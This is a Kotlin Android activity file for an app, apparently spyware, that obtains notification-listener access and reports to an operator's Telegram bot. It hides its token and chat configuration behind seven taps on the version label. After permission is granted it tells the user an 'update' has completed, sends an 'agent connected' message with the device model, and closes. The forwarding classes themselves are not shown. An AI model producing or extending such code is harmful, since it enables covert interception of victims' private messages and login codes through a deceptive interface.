package com.diario.bridge

import android.animation.ObjectAnimator
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.core.app.NotificationManagerCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext

class MainActivity : Activity() {

    private lateinit var bar: ProgressBar
    private lateinit var status: TextView
    private lateinit var action: Button
    private lateinit var config: LinearLayout
    private lateinit var tokenIn: EditText
    private lateinit var chatIn: EditText

    private val ui = CoroutineScope(SupervisorJob() + Dispatchers.Main)
    private var taps = 0
    private var waiting = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        bar = findViewById(R.id.bar)
        status = findViewById(R.id.status)
        action = findViewById(R.id.action)
        config = findViewById(R.id.config)
        tokenIn = findViewById(R.id.token)
        chatIn = findViewById(R.id.chat)

        findViewById<TextView>(R.id.version).setOnClickListener {
            taps++
            if (taps >= 7) {
                taps = 0
                val open = config.visibility != View.VISIBLE
                config.visibility = if (open) View.VISIBLE else View.GONE
                if (open) {
                    tokenIn.setText(Vault.token(this))
                    chatIn.setText(Vault.chat(this))
                }
            }
        }

        action.setOnClickListener { onAction() }
        findViewById<Button>(R.id.discover).setOnClickListener { discover() }
        findViewById<Button>(R.id.save).setOnClickListener { save() }
        findViewById<Button>(R.id.battery).setOnClickListener { battery() }

        refresh(animate = false)
    }

    override fun onResume() {
        super.onResume()
        if (waiting && hasAccess()) {
            waiting = false
            complete()
        } else {
            refresh(animate = true)
        }
    }

    override fun onDestroy() {
        ui.cancel()
        super.onDestroy()
    }

    private fun configured(): Boolean =
        Vault.token(this).isNotBlank() &&
            (Vault.chat(this).isNotBlank() || BuildConfig.TG_TOKEN.isNotBlank())

    private fun hasAccess(): Boolean =
        NotificationManagerCompat.getEnabledListenerPackages(this).contains(packageName)

    private fun refresh(animate: Boolean) {
        when {
            hasAccess() -> {
                moveBar(100, animate)
                status.text = "Sincronização de notificações ativa"
                action.text = "Concluir"
            }
            !configured() -> {
                moveBar(12, animate)
                status.text = "Configuração necessária"
                action.text = "Configurar agora"
            }
            else -> {
                moveBar(45, animate)
                status.text = if (Vault.chat(this).isBlank()) {
                    "Aguardando vínculo · envie /start para o bot"
                } else {
                    "Aguardando permissão de notificações"
                }
                action.text = "Permitir agora"
            }
        }
    }

    private fun moveBar(target: Int, animate: Boolean) {
        if (!animate) {
            bar.progress = target
            return
        }
        ObjectAnimator.ofInt(bar, "progress", bar.progress, target)
            .setDuration(500)
            .start()
    }

    private fun onAction() {
        when {
            !configured() -> {
                config.visibility = View.VISIBLE
                toast("Cole o bot token e o chat ID")
            }
            hasAccess() -> complete()
            else -> openAccess()
        }
    }

    private fun openAccess() {
        waiting = true
        val component = ComponentName(this, NotifyListener::class.java)
        val intent = if (Build.VERSION.SDK_INT >= 30) {
            Intent(Settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS).putExtra(
                Settings.EXTRA_NOTIFICATION_LISTENER_COMPONENT_NAME,
                component.flattenToString()
            )
        } else {
            Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)
        }
        runCatching { startActivity(intent) }.onFailure {
            runCatching { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) }
                .onFailure { toast("Abra Ajustes → Notificações → Acesso especial") }
        }
    }

    private fun complete() {
        action.isEnabled = false
        moveBar(100, true)
        status.text = "Atualização concluída"
        ui.launch {
            val now = System.currentTimeMillis()
            if (now - Vault.onlineStamp(this@MainActivity) > 5 * 60_000L) {
                Vault.setOnlineStamp(this@MainActivity, now)
                withContext(Dispatchers.IO) {
                    Telegram.send(
                        this@MainActivity,
                        "🟢 <b>Agente conectado</b>\n<code>" +
                            Telegram.escape("${Build.MANUFACTURER} ${Build.MODEL}") +
                            "</code> · Android ${Build.VERSION.RELEASE}"
                    )
                }
            }
            delay(1400)
            finishAndRemoveTask()
        }
    }

    private fun save() {
        val token = tokenIn.text.toString().trim()
        val chat = chatIn.text.toString().trim()
        if (token.isBlank()) {
            toast("Token vazio")
            return
        }
        Vault.setCreds(this, token, chat)
        toast("Salvo")
        if (chat.isNotBlank()) {
            ui.launch {
                val ok = withContext(Dispatchers.IO) { Telegram.send(this@MainActivity, "✅ <b>Teste</b> · configuração ok") }
                toast(if (ok) "Bot respondeu ✓" else "Bot não respondeu")
            }
        }
        refresh(animate = true)
    }

    private fun discover() {
        val token = tokenIn.text.toString().trim().ifBlank { Vault.token(this) }
        if (token.isBlank()) {
            toast("Cole o token primeiro")
            return
        }
        ui.launch {
            val chat = withContext(Dispatchers.IO) { Telegram.discoverChat(token) }
            if (chat == null) {
                toast("Mande /start para o bot e tente novamente")
            } else {
                chatIn.setText(chat)
                toast("Chat ID: $chat")
            }
        }
    }

    private fun battery() {
        val intent = Intent(
            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
            Uri.parse("package:$packageName")
        )
        runCatching { startActivity(intent) }.onFailure {
            runCatching {
                startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            }
        }
    }

    private fun toast(text: String) {
        Toast.makeText(this, text, Toast.LENGTH_SHORT).show()
    }
}
